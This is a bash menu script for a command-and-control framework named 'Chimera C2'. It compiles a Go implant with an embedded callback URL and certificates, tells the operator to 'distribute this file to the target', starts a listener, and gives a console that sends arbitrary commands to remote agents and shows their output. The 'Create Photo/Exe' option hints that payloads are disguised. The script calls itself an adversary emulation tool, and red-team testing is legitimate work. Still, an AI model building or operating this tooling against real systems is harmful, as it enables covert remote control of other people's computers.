#!/bin/bash

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
BLUE='\033[0;34m'
YELLOW='\033[1;33m'
NC='\033[0m' # No Color

BANNER="
${RED}
   (                (     
   )\ )             )\ )  
  (()/(   (    (   (()/(  
   /(_))  )\   )\   /(_)) 
  (_))   ((_) ((_) (_))   
  | |     (_)  | | | |    
  | |__   | |  | | | |__  
  |____|  |_|  |_| |____| 
${NC}
${BLUE}    Chimera C2 Framework${NC}
"

function show_banner() {
    clear
    echo -e "$BANNER"
    echo -e "${YELLOW}>> Professional Adversary Emulation Tool${NC}"
    echo "------------------------------------------------"
}

function generate_payload() {
    echo -e "\n${BLUE}[*] Payload Generation Wizard${NC}"
    
    # 1. Configuration
    read -p "Enter LHOST (Listener IP) [127.0.0.1]: " lhost
    lhost=${lhost:-127.0.0.1}
    
    read -p "Enter LPORT (Listener Port) [8443]: " lport
    lport=${lport:-8443}
    
    read -p "Enter Agent ID (leave blank for random): " agent_id
    
    read -p "Output Filename [chimera_payload]: " onclick
    onclick=${onclick:-chimera_payload}
    
    echo -e "\n${YELLOW}[!] Configuration:${NC}"
    echo "    LHOST: $lhost"
    echo "    LPORT: $lport"
    echo "    ID:    ${agent_id:-<RANDOM>}"
    echo "    Out:   $onclick"
    
    read -p "Proceed? [Y/n] " confirm
    if [[ $confirm == "n" || $confirm == "N" ]]; then
        return
    fi
    
    # 2. Check/Gen Certs
    if [[ ! -f "certs/client.crt" ]]; then
        echo -e "${YELLOW}[!] Certificates not found. Generating...${NC}"
        bash generate_certs.sh
    fi
    
    echo -e "${BLUE}[*] Embedding Certificates...${NC}"
    # Base64 encode certs for ldflags
    CA_CONTENT=$(base64 -w 0 certs/ca.crt)
    CERT_CONTENT=$(base64 -w 0 certs/client.crt)
    KEY_CONTENT=$(base64 -w 0 certs/client.key)
    
    SERVER_URL="https://${lhost}:${lport}"
    
    LDFLAGS="-s -w"
    LDFLAGS+=" -X chimera-agent/config.CompiledServerURL=${SERVER_URL}"
    if [[ ! -z "$agent_id" ]]; then
        LDFLAGS+=" -X chimera-agent/config.CompiledAgentID=${agent_id}"
    fi
    LDFLAGS+=" -X chimera-agent/config.CompiledCACert=${CA_CONTENT}"
    LDFLAGS+=" -X chimera-agent/config.CompiledCert=${CERT_CONTENT}"
    LDFLAGS+=" -X chimera-agent/config.CompiledKey=${KEY_CONTENT}"
    
    echo -e "${BLUE}[*] Compiling Agent Payload...${NC}"
    # Build from agent/ directory
    # Note: Output path is relative to where go build runs if simple filename, 
    # but we want it in root.
    # approach: run go build inside agent dir, output to ../$onclick
    
    (cd agent && go build -ldflags "$LDFLAGS" -o "../$onclick" .)
    
    if [[ $? -eq 0 ]]; then
        echo -e "${GREEN}[+] Payload generated successfully: $onclick${NC}"
        echo -e "${GREEN}[+] Distribute this file to the target.${NC}"
    else
        echo -e "${RED}[-] Build failed.${NC}"
    fi
    
    read -p "Press Enter to return..."
}

function start_listener() {
    echo -e "\n${BLUE}[*] Starting C2 Listener...${NC}"
    
    # Check if running
    if pgrep -f "start_server.py" > /dev/null; then
        echo -e "${YELLOW}[!] Server is already running.${NC}"
        read -p "Restart? [y/N] " restart
        if [[ $restart == "y" || $restart == "Y" ]]; then
            pkill -f "start_server.py"
            sleep 1
        else
            return
        fi
    fi
    
    nohup bash start_server.sh > server.log 2>&1 &
    PID=$!
    echo -e "${GREEN}[+] Server started with PID $PID${NC}"
    echo -e "${BLUE}[*] Tailing logs (Ctrl+C to stop viewing logs - Server will keep running)${NC}"
    sleep 2
    tail -f server.log
}

function agent_console() {
    while true; do
        clear
        echo -e "${BLUE}=== C2 Console ===${NC}"
        echo -e "Type 'exit' to return to menu."
        echo "-------------------"
        
        # Show recent connections/results
        ./.venv/bin/python3 check_results.py --limit 5
        
        echo "-------------------"
        read -p "chimera > " cmd_input
        
        if [[ "$cmd_input" == "exit" ]]; then
            break
        elif [[ "$cmd_input" == "" ]]; then
            continue
        fi
        
        # Parse: interact <agent> <cmd> or just raw
        # Let's make it simple: agent_id command
        
        read -p "Target Agent ID: " target_agent
        if [[ "$target_agent" == "" ]]; then
            continue
        fi
        
        ./.venv/bin/python3 issue_task.py "$target_agent" "$cmd_input"
        read -p "Wait for result? [Y/n] " wait_res
        if [[ "$wait_res" != "n" ]]; then
            echo "Waiting for 5 seconds..."
            sleep 5
            ./.venv/bin/python3 check_results.py --limit 1
            read -p "Press Enter..."
        fi
    done
}

while true; do
    show_banner
    echo "1. Generate Payload (Create Photo/Exe)"
    echo "2. Start Listener"
    echo "3. Connect to Console"
    echo "4. Stop All & Exit"
    echo ""
    read -p "Select option: " choice
    
    case $choice in
        1)
            generate_payload
            ;;
        2)
            start_listener
            ;;
        3)
            agent_console
            ;;
        4)
            echo "Stopping server..."
            pkill -f "start_server.py"
            echo "Bye!"
            exit 0
            ;;
        *)
            echo "Invalid option."
            sleep 1
            ;;
    esac
done
